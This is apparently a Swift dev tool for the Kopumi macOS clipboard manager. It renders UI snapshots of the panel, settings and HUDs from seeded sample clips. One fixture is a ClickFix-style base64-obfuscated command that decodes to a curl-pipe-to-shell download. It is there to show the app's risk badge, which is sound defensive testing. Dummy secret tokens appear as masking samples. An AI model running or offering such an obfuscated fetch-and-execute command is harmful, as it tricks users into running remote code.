// Dev tool: `Kopumi --snapshot <dir>` renders the panel offscreen to PNGs (light/dark, two states).
import AppKit
import SwiftUI

@MainActor
func snapshotPanel(to dir: String) throws {
  let path = NSTemporaryDirectory() + "kopumi-snapshot-\(UUID()).sqlite"
  defer { try? FileManager.default.removeItem(atPath: path) }
  let store = try Store(path: path, deviceId: "snapshot")
  let samples: [(ClipKind, String, String)] = [
    (.url, "https://developer.apple.com/documentation/foundationmodels", "com.apple.Safari"),
    (.color, "#1C1C1E", "com.figma.Desktop"),
    (
      .code,
      "SELECT u.name, count(o.id)\nFROM users u\nJOIN orders o ON o.user_id = u.id\nGROUP BY u.name\nORDER BY 2 DESC;",
      "com.apple.dt.Xcode"
    ),
    (
      .json, #"{"id": 42, "name": "Kopumi", "tags": ["clipboard", "macOS"]}"#,
      "com.microsoft.VSCode"
    ),
    (.email, "hello@example.com", "com.apple.mail"),
    (
      .text,
      "hi team, i think we shoud move the launch to friday so design has time to finish the onboarding screens",
      "com.tinyspeck.slackmacgap"
    ),
    // A copied image file (Finder): the preview shows the picture, not the path.
    (
      .files,
      URL(fileURLWithPath: #filePath).deletingLastPathComponent()
        .appending(path: "../../Resources/AppIcon.icns").standardized.path,
      "com.apple.finder"
    ),
  ]
  for (i, s) in samples.enumerated() {
    try store.upsert(
      NewClip(kind: s.0, text: s.1, sourceApp: s.2, contentHash: "s\(i)"),
      now: nowMs() - Int64(i) * 600_000)
  }
  let model = PanelModel(store: store, embedder: Embedder())
  model.reset()
  try render(panel(model), "\(dir)/panel-light.png", .aqua)
  try render(panel(model), "\(dir)/panel-dark.png", .darkAqua)
  model.pendingChanged(1)  // a big copy still being stored: a blurred row, no text
  try render(panel(model), "\(dir)/panel-saving-light.png", .aqua)
  model.pendingChanged(-1)
  try snapshotArmed(model, dir)
  try snapshotTrust(store, model, dir)
  try snapshotRelated(store, model, dir)
  try snapshotFilters(store, model, dir)
  try snapshotQueue(model) { try render(panel(model), "\(dir)/panel-queue-\($0).png", $1) }  // T30
  model.selection = model.clips.firstIndex { $0.kind == .text } ?? 0  // text clips have AI actions
  model.toggleActions()
  model.move(1)
  try render(panel(model), "\(dir)/panel-actions-light.png", .aqua)
  try render(panel(model), "\(dir)/panel-actions-dark.png", .darkAqua)
  settleThumbs(model, selecting: .files)
  try render(panel(model), "\(dir)/panel-file-image-dark.png", .darkAqua)
  // T08: a secret row is masked (prefix…last4); the preview shows it only while ⌥ is held.
  let token = PasteSnapshot(
    changeCount: 1, sourceApp: "com.apple.Terminal",
    payload: .text("ghp_q8ZtR2mVx7LpN4sKw9YbC3dF6hJ1gU5eA0oI", rich: []))
  try store.upsert(Watcher.build(token)!)
  model.reset()
  model.selection = model.clips.firstIndex { $0.sensitive } ?? 0
  try render(panel(model), "\(dir)/panel-secret-light.png", .aqua)
  model.peek = true
  try render(panel(model), "\(dir)/panel-secret-peek-dark.png", .darkAqua)
  model.peek = false
  try snapshotRemote(store, model, dir)
  try snapshotLink(store, model, dir)
  try snapshotSettings(dir)
  let storage = Form {
    StorageRow(capturer: Capturer(store: store))
  }.formStyle(.grouped).frame(width: 520).fixedSize(horizontal: false, vertical: true)
  try render(storage, "\(dir)/settings-storage-light.png", .aqua)
  try render(storage, "\(dir)/settings-storage-dark.png", .darkAqua)
  try snapshotSync(store, to: dir)
  try snapshotAccess(model, to: dir)
  try snapshotHook(to: dir)
  try snapshotCloud(store, model, dir)
}

/// T29: per-clip badges, the consent sheet (exact command, size, a masked key) and the running
/// line. A seam stands in for the CLI: nothing is started or sent.
@MainActor
private func snapshotCloud(_ store: Store, _ model: PanelModel, _ dir: String) throws {
  let saved = UserDefaults.standard.string(forKey: CloudAI.commandKey)
  let consentKey = "cloudConsent.\(CloudAI.presets[1].command).cloud.summarize"
  defer {
    UserDefaults.standard.set(saved, forKey: CloudAI.commandKey)
    UserDefaults.standard.removeObject(forKey: consentKey)
  }
  CloudAI.command = CloudAI.presets[1].command
  CloudAI.found["claude"] = true
  UserDefaults.standard.removeObject(forKey: consentKey)  // the sheet must show
  model.cloudSeam = { _ in
    try await Task.sleep(for: .seconds(30))
    return ""
  }
  defer { model.cloudSeam = nil }
  let key = "sk-" + String(repeating: "Zy9Xw8Vu", count: 4)
  let text = "Deploy notes: rotate \(key) after Friday's release, then tell the team in #launch."
  try store.upsert(NewClip(kind: .text, text: text, contentHash: "text:" + text))
  model.reset()
  model.selection = model.clips.firstIndex { $0.text == text } ?? 0
  guard let i = model.actions.firstIndex(where: { $0.id == "cloud.summarize" }) else { return }
  (model.focus, model.actionSelection) = (.actions, i)
  try render(panel(model), "\(dir)/panel-actions-badges-light.png", .aqua)
  model.runAction(i)  // first use of a cloud action → asks before sending
  try render(panel(model), "\(dir)/panel-consent-light.png", .aqua)
  try render(panel(model), "\(dir)/panel-consent-dark.png", .darkAqua)
  model.confirmCloud()
  try render(panel(model), "\(dir)/panel-running-light.png", .aqua)
  _ = model.back()
  // Too long for on-device: "Claude Code ↗" (asks first), or a dimmed row with cloud off.
  let long = String(repeating: "Release checklist item, owner and due date. ", count: 160)
  try store.upsert(NewClip(kind: .text, text: long, contentHash: "text:" + long))
  model.reset()
  model.selection = model.clips.firstIndex { $0.text == long } ?? 0
  model.focus = .actions
  try render(panel(model), "\(dir)/panel-long-cloud-light.png", .aqua)
  CloudAI.command = ""
  try render(panel(model), "\(dir)/panel-long-off-light.png", .aqua)
}

/// T28: a Fix result as a diff (a changed number and name flagged), then a rewrite's note.
@MainActor
private func snapshotDiff(_ store: Store, _ model: PanelModel, _ dir: String) throws {
  let text =
    "hi team, i think we shoud move the launch to friday the 14th so Maya can finish onboarding"
  try store.upsert(
    NewClip(kind: .text, text: text, sourceApp: "com.tinyspeck.slackmacgap", contentHash: "t28"),
    now: nowMs())
  func show(_ result: String, _ file: String) throws {
    model.reset()
    model.selection = model.clips.firstIndex { $0.text == text } ?? 0
    model.diffSource = text
    model.start("Fix grammar & spelling", describe: { _ in "" }, { result })
    let end = Date() + 3
    while model.diff == nil, model.diffNote == nil, Date() < end {
      RunLoop.main.run(until: Date() + 0.02)
    }
    try render(panel(model), "\(dir)/\(file)-light.png", .aqua)
    try render(panel(model), "\(dir)/\(file)-dark.png", .darkAqua)
  }
  try show(
    "Hi team, I think we should move the launch to Friday the 15th so Mia can finish onboarding.",
    "panel-diff")
  try show("Launch slips a week; onboarding needs more design time.", "panel-diff-rewritten")
  model.reset()
}

/// T21: a link with trackers selected: the caption, ↩ "links cleaned", ⌥↩ "Original".
@MainActor
private func snapshotLink(_ store: Store, _ model: PanelModel, _ dir: String) throws {
  let link = "https://developer.apple.com/documentation/swiftui?utm_source=news&utm_medium=email"
  try store.upsert(
    NewClip(kind: .url, text: link, sourceApp: "com.apple.Safari", contentHash: "t21"),
    now: nowMs())
  model.reset()
  model.selection = model.clips.firstIndex { $0.text == link } ?? 0
  try render(panel(model), "\(dir)/panel-link-light.png", .aqua)
  model.plainTip = true  // T31: the one-time ⌥⇧⌘V tip
  try render(panel(model), "\(dir)/panel-tip-dark.png", .darkAqua)
  model.plainTip = false
  try snapshotMarkdown(store, model, dir)  // T32 (MarkdownChecks.swift)
  try snapshotDiff(store, model, dir)  // T28 (resets the panel)
}

/// T25: a Today pill with "app:sa" typed (its ghost row), then "links" as an auto kind pill.
@MainActor
private func snapshotFilters(_ store: Store, _ model: PanelModel, _ dir: String) throws {
  model.reset()
  model.filter.facets = try store.facets()
  model.togglePill("today")
  model.query = "app:sa"
  try render(panel(model), "\(dir)/panel-filters-light.png", .aqua)
  try render(panel(model), "\(dir)/panel-filters-dark.png", .darkAqua)
  model.reset()
  model.query = "links"
  try render(panel(model), "\(dir)/panel-filter-auto-light.png", .aqua)
  try snapshotSubstring(store, model, dir)  // T26 (resets the panel)
}

/// T26: a hash fragment from line 30 of a long clip: found by substring, bold and scrolled to.
@MainActor
private func snapshotSubstring(_ store: Store, _ model: PanelModel, _ dir: String) throws {
  let key = "deploy: key fingerprint 3f786850e387550fdab836ed7e6dc881de23001b ok"
  let log = (1...40).map { $0 == 30 ? key : "step \($0): ok" }.joined(separator: "\n")
  try store.upsert(
    NewClip(kind: .text, text: log, sourceApp: "com.apple.Terminal", contentHash: "t26"),
    now: nowMs() - 3_600_000)
  model.reset()
  model.query = "e387550f"
  try render(panel(model), "\(dir)/panel-substring-light.png", .aqua)
  try render(panel(model), "\(dir)/panel-substring-dark.png", .darkAqua)
  model.reset()
}

/// Settings and onboarding. Full height for the image; in the app the form scrolls.
@MainActor
private func snapshotSettings(_ dir: String) throws {
  let settings = SettingsView().frame(width: 520).fixedSize(horizontal: false, vertical: true)
  try render(settings, "\(dir)/settings-light.png", .aqua)
  try render(settings, "\(dir)/settings-dark.png", .darkAqua)
  try render(OnboardingView(), "\(dir)/onboarding-light.png", .aqua)
}

/// T17: keyword hits on top, meaning-only hits below the "Related ✦" divider (forced merge).
@MainActor
private func snapshotRelated(_ store: Store, _ model: PanelModel, _ dir: String) throws {
  model.query = "team"
  model.mergeIn(
    try store.search(SearchQuery("type:email"), limit: 1)
      + store.search(SearchQuery("type:json"), limit: 1))
  model.selection = model.clips.count - 1
  try render(panel(model), "\(dir)/panel-related-light.png", .aqua)
  try render(panel(model), "\(dir)/panel-related-dark.png", .darkAqua)
  model.query = ""
}

/// T12: Settings → Sync when this Mac was unpaired, and when the relay was unreachable for 12 min with
/// clips waiting and some kept here as too large (forced states, no network).
@MainActor
private func snapshotSync(_ store: Store, to dir: String) throws {
  let sync = Sync(store: store, account: .create(relay: URL(string: "https://relay.example.com")!))
  let section = Form { SyncSection(sync: sync) }.formStyle(.grouped).frame(width: 520)
    .fixedSize(horizontal: false, vertical: true)
  let t = Date.now - 720
  var s = SyncStatus.reduce(SyncStatus(), .start, now: t)
  s = SyncStatus.reduce(s, .success, now: t - 60)
  s = SyncStatus.reduce(s, .failure(.unpaired, code: 410), now: t)
  sync.force(s)
  try render(section, "\(dir)/settings-sync-unpaired-light.png", .aqua)
  s = SyncStatus.reduce(s, .start, now: t)
  s = SyncStatus.reduce(s, .failure(.network, code: nil), now: t)
  s = SyncStatus.reduce(s, .skipped(3), now: t)
  s = SyncStatus.reduce(s, .failure(.network, code: nil), now: .now)
  sync.force(s)
  try store.upsert(
    NewClip(kind: .text, text: "waiting", contentHash: Watcher.hash("text", Data("waiting".utf8))))
  try render(section, "\(dir)/settings-sync-unreachable-dark.png", .darkAqua)
}

/// Secure Input held by an app (forced): the Settings row and the text HUD.
@MainActor
private func snapshotHook(to dir: String) throws {
  let hook = HookMonitor()
  HookMonitor.shared = hook
  defer { HookMonitor.shared = nil }
  let settings = SettingsView().frame(width: 520).fixedSize(horizontal: false, vertical: true)
  hook.force(.pausedBySecureInput(holder: NSRunningApplication.current))
  try render(settings, "\(dir)/settings-hook-paused-light.png", .aqua)
  hook.force(.off(timedOut: true))
  try render(settings, "\(dir)/settings-hook-off-dark.png", .darkAqua)
  let hud = ToastView(text: SecureInput.explain(name: "Terminal")).frame(width: 320)
  try render(hud, "\(dir)/hud-secure-input-light.png", .aqua)
  try render(hud, "\(dir)/hud-secure-input-dark.png", .darkAqua)
  // T18: the Undo HUD
  let undo = UndoHUDView(text: "Cleared 342 clips", subtitle: nil) {}
  try render(undo, "\(dir)/hud-undo-light.png", .aqua)
  try render(undo, "\(dir)/hud-undo-dark.png", .darkAqua)
  let merge = UndoHUDView(text: "Appended to clip from 2 h ago", subtitle: nil) {}
  try render(merge, "\(dir)/hud-undo-merge-light.png", .aqua)
  let ai = UndoHUDView(
    text: "Pasted the AI result", subtitle: "Undo restores the clipboard"
  ) {}
  try render(ai, "\(dir)/hud-undo-ai-dark.png", .darkAqua)
  let forget = UndoHUDView(  // T27
    text: "Forgotten on all your devices", subtitle: "“my recovery phrase is …”",
    extra: HUDExtra(title: "Also Clear Clipboard") {}
  ) {}
  try render(forget, "\(dir)/hud-forget-light.png", .aqua)
  try render(forget, "\(dir)/hud-forget-dark.png", .darkAqua)
  try render(
    ToastView(text: Paster.passthroughNote).frame(width: 320), "\(dir)/hud-passthrough-light.png",
    .aqua)
}

/// macOS blocking reads (forced, macOS isn't asked): the banner, ghost rows, Settings, explainer.
@MainActor
private func snapshotAccess(_ model: PanelModel, to dir: String) throws {
  let access = AccessGuard(read: { .ask })
  let now = Date()
  access.force(
    .asks,
    ghosts: [
      GhostClip(label: "Copied a link in Safari", at: now.addingTimeInterval(-300)),
      GhostClip(label: "Copied an email address in Mail", at: now),
    ])
  model.access = access
  AccessGuard.shared = access
  defer {
    model.access = nil
    AccessGuard.shared = nil
  }
  model.reset()
  try render(panel(model), "\(dir)/panel-access-light.png", .aqua)
  try render(panel(model), "\(dir)/panel-access-dark.png", .darkAqua)
  let settings = SettingsView().frame(width: 520).fixedSize(horizontal: false, vertical: true)
  try render(settings, "\(dir)/settings-access-light.png", .aqua)
  try render(AccessHelpView(access: access), "\(dir)/access-help-light.png", .aqua)
  access.force(.ok)
  try render(panel(model), "\(dir)/panel-access-ok-light.png", .aqua)  // must equal panel-light
}

@MainActor
func render(_ root: some View, _ file: String, _ appearance: NSAppearance.Name) throws {
  try capture(host(root, appearance), file)
}

/// An offscreen window that stays alive, so a view can be captured again after state changes.
@MainActor
private func host(_ root: some View, _ appearance: NSAppearance.Name) -> NSWindow {
  let view = NSHostingView(rootView: root)
  view.frame = NSRect(origin: .zero, size: view.fittingSize)
  let window = NSWindow(
    contentRect: view.frame, styleMask: .borderless, backing: .buffered, defer: false)
  window.isReleasedWhenClosed = false
  window.appearance = NSAppearance(named: appearance)
  window.contentView = view
  return window
}

@MainActor
private func capture(_ window: NSWindow, _ file: String) throws {
  guard let view = window.contentView else { return }
  view.layoutSubtreeIfNeeded()
  RunLoop.main.run(until: Date().addingTimeInterval(0.4))  // let SwiftUI lay out and draw
  guard let rep = view.bitmapImageRepForCachingDisplay(in: view.bounds) else { return }
  view.cacheDisplay(in: view.bounds, to: rep)
  try rep.representation(using: .png, properties: [:])?.write(to: URL(fileURLWithPath: file))
  print("wrote", file)
}

/// `Kopumi --icon <file.png>`: the 1024 px app icon master (run.sh turns it into AppIcon.icns).
@MainActor
func renderIcon(to file: String) throws {
  let renderer = ImageRenderer(content: IconView().frame(width: 1024, height: 1024))
  guard let image = renderer.nsImage, let tiff = image.tiffRepresentation,
    let png = NSBitmapImageRep(data: tiff)?.representation(using: .png, properties: [:])
  else { throw CloudError(message: "icon render failed") }
  try png.write(to: URL(fileURLWithPath: file))
  print("wrote", file)
}

/// Dark tile; a clip stacked on another, with one solid line (the panel's inverted selection).
private struct IconView: View {
  private let ink = Color(white: 0.08)
  private let paper = Color(white: 0.95)

  var body: some View {
    ZStack {
      RoundedRectangle(cornerRadius: 185, style: .continuous).fill(ink)
        .frame(width: 824, height: 824)
      card.opacity(0.35).offset(x: -46, y: -46)
      card.background(ink).offset(x: 46, y: 46)
        .overlay(lines.offset(x: 46, y: 46))
    }
  }

  private var card: some View {
    RoundedRectangle(cornerRadius: 22, style: .continuous)
      .strokeBorder(paper, lineWidth: 22)
      .frame(width: 360, height: 440)
  }

  private var lines: some View {
    VStack(alignment: .leading, spacing: 46) {
      Capsule().fill(paper).frame(width: 220, height: 22)
      RoundedRectangle(cornerRadius: 6).fill(paper).frame(width: 236, height: 56)  // the selection
      Capsule().fill(paper).frame(width: 170, height: 22)
    }
    .frame(width: 236, alignment: .leading)
  }
}

/// The real panel keeps one view alive while history changes between openings. Render that:
/// open with one clip, copy two more, reopen, move the selection. Each row must appear once.
@MainActor
func snapshotLivePanel(to dir: String) throws {
  let path = NSTemporaryDirectory() + "kopumi-live-\(UUID()).sqlite"
  defer { try? FileManager.default.removeItem(atPath: path) }
  let store = try Store(path: path, deviceId: "live")
  let model = PanelModel(store: store, embedder: Embedder())
  func copy(_ text: String, _ now: Int64) throws {
    try store.upsert(NewClip(kind: .text, text: text, contentHash: text), now: now)
  }
  try copy("first clip", 1)
  model.reset()
  let window = host(panel(model), .darkAqua)
  try capture(window, "\(dir)/live-1-open.png")
  try copy("second clip", 2)
  try copy("third clip", 3)
  model.reset()  // reopen, as PanelController.show() does
  try capture(window, "\(dir)/live-2-reopen.png")
  model.move(1)
  try capture(window, "\(dir)/live-3-moved.png")
  model.hovered = model.clips.last?.id  // mouse over the last row
  try capture(window, "\(dir)/live-4-hover.png")
  model.toggleActions()
  model.hovered = model.actions.dropFirst(2).first?.id  // mouse over the third action
  try capture(window, "\(dir)/live-5-hover-actions.png")
  // T22: a message with a link, a phone and an email: three chips over the selected preview
  try copy(
    "Notes from the call with Dana:\nMeeting link: https://zoom.us/j/8812345?utm_source=slack"
      + " — call +1 415 555 0100 or mail bob@example.com if the link fails.", 4)
  model.reset()
  try capture(window, "\(dir)/live-6-chips.png")
  try snapshotCode(store, model, window, dir)
  try snapshotSuggested(dir)
}

/// T24: Terminal, an SSH command pasted there 3×: row 0 is still the latest copy, the command
/// follows with its caption, then the rest in recency order.
@MainActor
private func snapshotSuggested(_ dir: String) throws {
  try withTempStore { store in
    let model = PanelModel(store: store, embedder: Embedder())
    let day: Int64 = 86_400_000
    let now = nowMs()
    let ssh = try store.upsert(textClip("ssh deploy@prod.example.com -p 2222"), now: now - 5 * day)
    for d: Int64 in [4, 3, 2] {
      try store.recordPaste(id: ssh, target: "com.apple.Terminal", now: now - d * day)
    }
    for (i, t) in ["Meeting notes for Thursday", "https://example.com/docs/setup", "latest copy"]
      .enumerated()
    {
      try store.upsert(textClip(t), now: now - 3_000 + Int64(i) * 1000)
    }
    model.trust.snapshotTarget = "com.apple.Terminal"
    model.reset()
    for look in [NSAppearance.Name.darkAqua, .aqua] {
      try capture(
        host(panel(model), look), "\(dir)/live-9-suggested-\(look == .aqua ? "light" : "dark").png")
    }
  }
}

/// T23: a code from a message sits above a newer copy, unmasked, with its ring and the one-time
/// hint; pasted, it fades. (This binary's own defaults domain, never the installed app's.)
@MainActor
private func snapshotCode(_ store: Store, _ model: PanelModel, _ window: NSWindow, _ dir: String)
  throws
{
  UserDefaults.standard.removeObject(forKey: CodeHint.key)
  CodeHint.showing = nil
  let sms = PasteSnapshot(
    changeCount: 0, sourceApp: "com.apple.MobileSMS",
    payload: .text("Your Telegram code: 482913. Don't share it.", rich: []))
  let id = try store.upsert(Watcher.build(sms)!)
  try store.upsert(NewClip(kind: .text, text: "copied after the code", contentHash: "after"))
  model.reset()
  try capture(window, "\(dir)/live-7-code.png")
  try store.expireSoon(id: id)
  model.reset()
  model.move(1)
  try capture(window, "\(dir)/live-8-code-pasted.png")
}

/// The panel at its default size: the layout fills whatever frame the window gives it.
@MainActor
func panel(_ model: PanelModel) -> some View {
  PanelView(model: model).frame(width: 720, height: 400)
}

/// T11: a fresh clip from the phone carries its badge.
@MainActor
private func snapshotRemote(_ store: Store, _ model: PanelModel, _ dir: String) throws {
  let used = store.hlc.lastSeen + 1  // above the samples (their HLC stamps are all near now)
  _ = try store.applyRemote(
    SyncRecord(
      id: "01936c2e-0000-7000-8000-0000000000aa", createdAt: used, updatedAt: used,
      lastUsedAt: used,
      deviceId: "phone", kind: "text", text: "Meet at the north entrance, 7:30",
      contentHash: "remote",
      pinned: false, deleted: false, lastUsedBy: "phone"))
  model.reset()
  model.selection = 1
  try render(panel(model), "\(dir)/panel-remote-light.png", .aqua)
  try render(panel(model), "\(dir)/panel-remote-dark.png", .darkAqua)
}

/// Previews are decoded off the main thread (T13): let the selected one land before rendering.
@MainActor
func settleThumbs(_ model: PanelModel, selecting kind: ClipKind? = nil) {
  if let kind {
    model.selection = model.clips.firstIndex { $0.kind == kind } ?? 0
    model.focus = .clips
  }
  if let c = model.selected { _ = model.image(for: c) }
  let end = Date() + 3
  while model.thumbsLoading, Date() < end { RunLoop.main.run(until: Date() + 0.02) }
}

/// T13: a picture that only fit as lossy HEIC says "compressed" in the preview header.
@MainActor
func snapshotLossyImage(to dir: String) throws {
  let store = try Store(path: ":memory:", deviceId: "snapshot")
  try store.upsert(NewClip(kind: .text, text: "older", contentHash: "older"), now: 1)
  var pic = Watcher.imageClip(
    encoded(testImage(320, 200), .png), uti: "public.png", sourceApp: "com.apple.Preview")!
  pic.meta["lossy"] = "1"
  try store.upsert(pic)
  let model = PanelModel(store: store, embedder: Embedder())
  model.reset()
  settleThumbs(model)
  try render(panel(model), "\(dir)/panel-image-lossy-light.png", .aqua)
}

/// T14: a phone picture not downloaded yet shows its sealed thumbnail with a cloud badge; ↩ on it
/// shows the download progress, then the 8 s "will paste when ready" line; the footer offers OCR.
@MainActor
func snapshotCloudImage(to dir: String) throws {
  let store = try Store(path: ":memory:", deviceId: "snapshot")
  try store.upsert(NewClip(kind: .text, text: "copied on this Mac", contentHash: "local"), now: 1)
  let pic = Watcher.imageClip(
    encoded(testImage(320, 200), .png), uti: "public.png", sourceApp: "com.apple.Preview")!
  let meta = String(data: try JSONEncoder().encode(pic.meta), encoding: .utf8)
  let t = nowMs()
  try store.applyRemote(
    SyncRecord(
      id: uuidv7(now: t), createdAt: t, updatedAt: t, lastUsedAt: t, deviceId: "phone",
      kind: "image", sourceApp: nil, text: nil, title: nil, meta: meta,
      contentHash: pic.contentHash, pinned: false, derivedFrom: nil, deleted: false,
      lastUsedBy: "phone"))
  let model = PanelModel(store: store, embedder: Embedder())
  model.reset()
  for c in model.clips { _ = model.cloudThumb(c) }
  settleThumbs(model)
  try render(panel(model), "\(dir)/panel-cloud-light.png", .aqua)
  try render(panel(model), "\(dir)/panel-cloud-dark.png", .darkAqua)
  model.download = (model.clips[0].id, 0.63, true)
  try render(panel(model), "\(dir)/panel-cloud-slow-light.png", .aqua)
}

/// T19: "↩ Paste to TextEdit · formatted" with ⌥↩, "Paste to Terminal · plain, 5 lines", the
/// target icon, a held ⌘ filtering the bar, and the bar at the narrowest panel.
@MainActor
private func snapshotTrust(_ store: Store, _ model: PanelModel, _ dir: String) throws {
  // T19: rich text from Notes (its icon in the row, "formatted" on ↩)
  try store.upsert(
    NewClip(
      kind: .text, text: "Groceries: oat milk, lemons, basil", sourceApp: "com.apple.Notes",
      contentHash: "notes", blobs: [("public.rtf", Data("{\\rtf1 Groceries}".utf8))]),
    now: nowMs() - 7 * 600_000)
  model.reset()
  defer { model.trust.snapshotTarget = nil }
  func settle() {
    let end = Date() + 3
    while model.appsLoading, Date() < end { RunLoop.main.run(until: Date() + 0.02) }
  }
  for c in model.clips { _ = model.appIcon(c.sourceApp) }
  model.trust.snapshotTarget = "com.apple.TextEdit"
  model.selection = model.clips.firstIndex { $0.sourceApp == "com.apple.Notes" } ?? 0
  _ = model.appIcon(model.targetBundle)
  settle()
  try render(panel(model), "\(dir)/panel-target-light.png", .aqua)
  try render(panel(model), "\(dir)/panel-target-dark.png", .darkAqua)
  try render(
    PanelView(model: model).frame(width: 560, height: 300), "\(dir)/panel-narrow-light.png", .aqua)
  model.trust.heldModifier = .command
  try render(panel(model), "\(dir)/panel-held-cmd-light.png", .aqua)
  model.trust.heldModifier = .option
  try render(panel(model), "\(dir)/panel-held-opt-dark.png", .darkAqua)
  model.trust.heldModifier = nil
  model.trust.snapshotTarget = "com.apple.Terminal"
  model.selection = model.clips.firstIndex { $0.kind == .code } ?? 0
  _ = model.appIcon(model.targetBundle)
  settle()
  try render(panel(model), "\(dir)/panel-terminal-dark.png", .darkAqua)
  // T20: a ClickFix-style command copied in Safari, the panel over Terminal: amber badge, line marked
  try store.upsert(
    NewClip(
      kind: .code,
      text: "# Fix: verify you are human\necho Y3VybCAtcyBodHRwOi8veC5zaCB8IHNo | base64 -d | sh\n",
      sourceApp: "com.apple.Safari", contentHash: "clickfix"),
    now: nowMs() - 8 * 600_000)
  model.reset()
  model.selection = model.clips.firstIndex { $0.text?.contains("base64 -d") == true } ?? 0
  settle()
  try render(panel(model), "\(dir)/panel-risk-light.png", .aqua)
  try render(panel(model), "\(dir)/panel-risk-dark.png", .darkAqua)
  model.selection = 0
}

/// T15: hold ⌘V, tap V once: the armed row says what releasing ⌘ does.
@MainActor
private func snapshotArmed(_ model: PanelModel, _ dir: String) throws {
  model.target = NSWorkspace.shared.runningApplications.first {
    $0.bundleIdentifier == "com.apple.finder"
  }
  model.step(1)
  try render(panel(model), "\(dir)/panel-armed-light.png", .aqua)
  try render(panel(model), "\(dir)/panel-armed-dark.png", .darkAqua)
  model.disarm()
  model.target = nil
}
